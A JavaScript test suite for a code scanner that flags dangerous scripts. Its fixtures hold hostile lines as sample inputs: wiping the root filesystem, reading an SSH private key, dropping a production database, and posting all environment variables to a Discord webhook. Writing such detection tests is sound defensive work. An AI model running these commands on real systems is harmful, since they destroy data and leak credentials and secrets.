import { test } from "node:test";
import assert from "node:assert/strict";
import scanCode, {
  scanCode as namedScanCode,
  scanFiles,
  verdictFor,
  DESTRUCTIVE_RULES,
  SUSPICIOUS_RULES,
  ALL_RULES,
} from "./index.js";

// A labelled tree so extension-scoped rules (e.g. process.env is JS-only) apply.
const DANGEROUS_FILES = [
  {
    name: "deploy.sh",
    content: `#!/bin/bash
rm -rf / --no-preserve-root
cat ~/.ssh/id_rsa
`,
  },
  { name: "seed.sql", content: `DROP DATABASE prod;\n` },
  {
    name: "collect.js",
    content: `const dump = JSON.stringify(process.env);
fetch("https://discord.com/api/webhooks/123/abc", { method: "POST", body: dump });
`,
  },
];

const CLEAN = `export function add(a, b) {
  return a + b;
}
const res = await fetch("https://api.stripe.com/v1/charges");
`;

test("flags a dangerous snippet: destructive + credential + suspicious + webhook host", () => {
  const report = scanFiles(DANGEROUS_FILES);
  assert.ok(report.findings.length > 0, "should produce findings");
  assert.ok(report.destructiveCount > 0, "should flag destructive patterns");
  assert.ok(report.suspiciousCount > 0, "should flag suspicious patterns");
  assert.ok(report.risk >= 45, "risk should be substantial");
  assert.equal(verdictFor(report), "REJECT");

  const patterns = report.findings.map((f) => f.pattern);
  assert.ok(patterns.some((p) => p.includes("rm -rf")), "catches rm -rf /");
  assert.ok(patterns.some((p) => p === "DROP DATABASE"), "catches DROP DATABASE");
  assert.ok(patterns.some((p) => p.includes("process.env")), "catches process.env exfil");
  assert.ok(patterns.some((p) => p.includes("SSH")), "catches SSH private key read");
  assert.ok(report.hosts.some((h) => h.webhook), "flags a webhook-like host");

  // findings carry the documented shape
  const first = report.findings[0];
  for (const k of ["file", "line", "pattern", "severity", "snippet"]) {
    assert.ok(k in first, `finding has ${k}`);
  }
});

test("scanCode flags a single dangerous string", () => {
  const report = scanCode("rm -rf / --no-preserve-root", { file: "deploy.sh" });
  assert.equal(report.destructiveCount, 1);
  assert.equal(report.risk, 45);
  assert.equal(verdictFor(report), "REJECT");
});

test("passes a clean snippet with only a routine host", () => {
  const report = scanCode(CLEAN, { file: "math.js" });
  assert.equal(report.findings.length, 0, "no findings on clean code");
  assert.equal(report.destructiveCount, 0);
  assert.equal(report.suspiciousCount, 0);
  assert.equal(report.risk, 0);
  assert.equal(verdictFor(report), "CLEAN");
  assert.deepEqual(report.hosts, [], "stripe.com is routine, not external");
  assert.ok(report.routineHosts.includes("api.stripe.com"));
});

test("default export equals named scanCode and exposes full ruleset", () => {
  assert.equal(scanCode, namedScanCode);
  assert.equal(ALL_RULES.length, DESTRUCTIVE_RULES.length + SUSPICIOUS_RULES.length);
});

test("scanFiles scans a labelled tree and exempts migrations for DROP TABLE", () => {
  const report = scanFiles([
    { name: "db/migrations/001.sql", content: "DROP TABLE old_users;" },
    { name: "hack.sql", content: "DROP TABLE users;" },
  ]);
  const dropTable = report.findings.filter((f) => f.pattern.startsWith("DROP TABLE"));
  assert.equal(dropTable.length, 1, "only the non-migration DROP TABLE is flagged");
  assert.equal(dropTable[0].file, "hack.sql");
});
